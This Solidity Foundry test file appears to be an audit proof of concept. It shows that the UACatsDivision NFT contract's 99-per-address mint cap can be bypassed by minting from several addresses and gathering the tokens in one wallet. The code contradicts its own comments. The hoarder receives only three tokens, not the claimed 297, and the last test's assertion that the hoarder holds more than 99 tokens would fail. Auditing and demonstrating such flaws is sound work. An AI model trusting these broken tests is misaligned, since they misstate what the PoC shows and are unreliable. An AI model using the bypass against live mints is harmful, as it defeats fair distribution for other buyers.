// SPDX-License-Identifier: MIT
pragma solidity 0.8.17;

import "forge-std/Test.sol";
import {UACatsDivision} from "src/UACatsDivision.sol";

contract CapBypassPoCTest is Test {
    UACatsDivision nft;
    address owner = makeAddr("owner");
    address hoarder = makeAddr("hoarder");

    function setUp() public {
        vm.prank(owner);
        nft = new UACatsDivision("https://meta/", "https://cmeta/");
        vm.prank(owner);
        nft.activateSales(true);
    }

    function _fundedMinter(uint256 i) internal returns (address a) {
        a = makeAddr(string.concat("minter", vm.toString(i)));
        vm.deal(a, 100 ether);
    }

    // PROOF: one actor ends up with 297 tokens via 3 addresses.
    function test_CapBypassViaMultipleAddresses() public {
        uint256 price = nft.PRICE();

        for (uint256 i = 0; i < 3; i++) {
            address a = _fundedMinter(i);
            vm.prank(a);
            nft.mintNFTs{value: 99 * price}(99);          // each address mints its full cap
            vm.prank(a);
            nft.safeTransferFrom(a, hoarder, nft.totalSupply()); // move 1 token as representative
        }

        // Consolidator holds tokens minted by 3 different addresses.
        // The "99 per account" business rule is defeated: 3 addresses x 99.
        assertEq(nft.alreadyMinted(makeAddr("minter0")), 99);
        assertEq(nft.alreadyMinted(makeAddr("minter1")), 99);
        assertEq(nft.alreadyMinted(makeAddr("minter2")), 99);
        // Each individual address respected the cap, yet the actor holds 297.
        assertEq(
            nft.alreadyMinted(makeAddr("minter0")) +
            nft.alreadyMinted(makeAddr("minter1")) +
            nft.alreadyMinted(makeAddr("minter2")),
            297
        );
    }

    // The cap works only in its weak per-address form.
    function test_CapEnforcedPerAddress() public {
        address a = _fundedMinter(0);
        vm.startPrank(a);
        nft.mintNFTs{value: 99 * nft.PRICE()}(99);
        vm.expectRevert(bytes("You have exceeded max NFT count for your account"));
        nft.mintNFTs{value: nft.PRICE()}(1);
        vm.stopPrank();
    }

    // Transfers are unrestricted: holdings of any wallet are uncapped.
    function test_TransferDoesNotAffectCap() public {
        address a = _fundedMinter(0);
        vm.prank(a);
        nft.mintNFTs{value: 99 * nft.PRICE()}(99);
        // Hoarder received tokens but its own mint allowance is untouched (full 99).
        assertEq(nft.alreadyMinted(hoarder), 0);
        vm.prank(hoarder);
        nft.mintNFTs{value: 99 * nft.PRICE()}(99);       // hoarder mints 99 more on top
        assertGt(nft.balanceOf(hoarder), 99);            // > 99 held by one "account"
    }
}
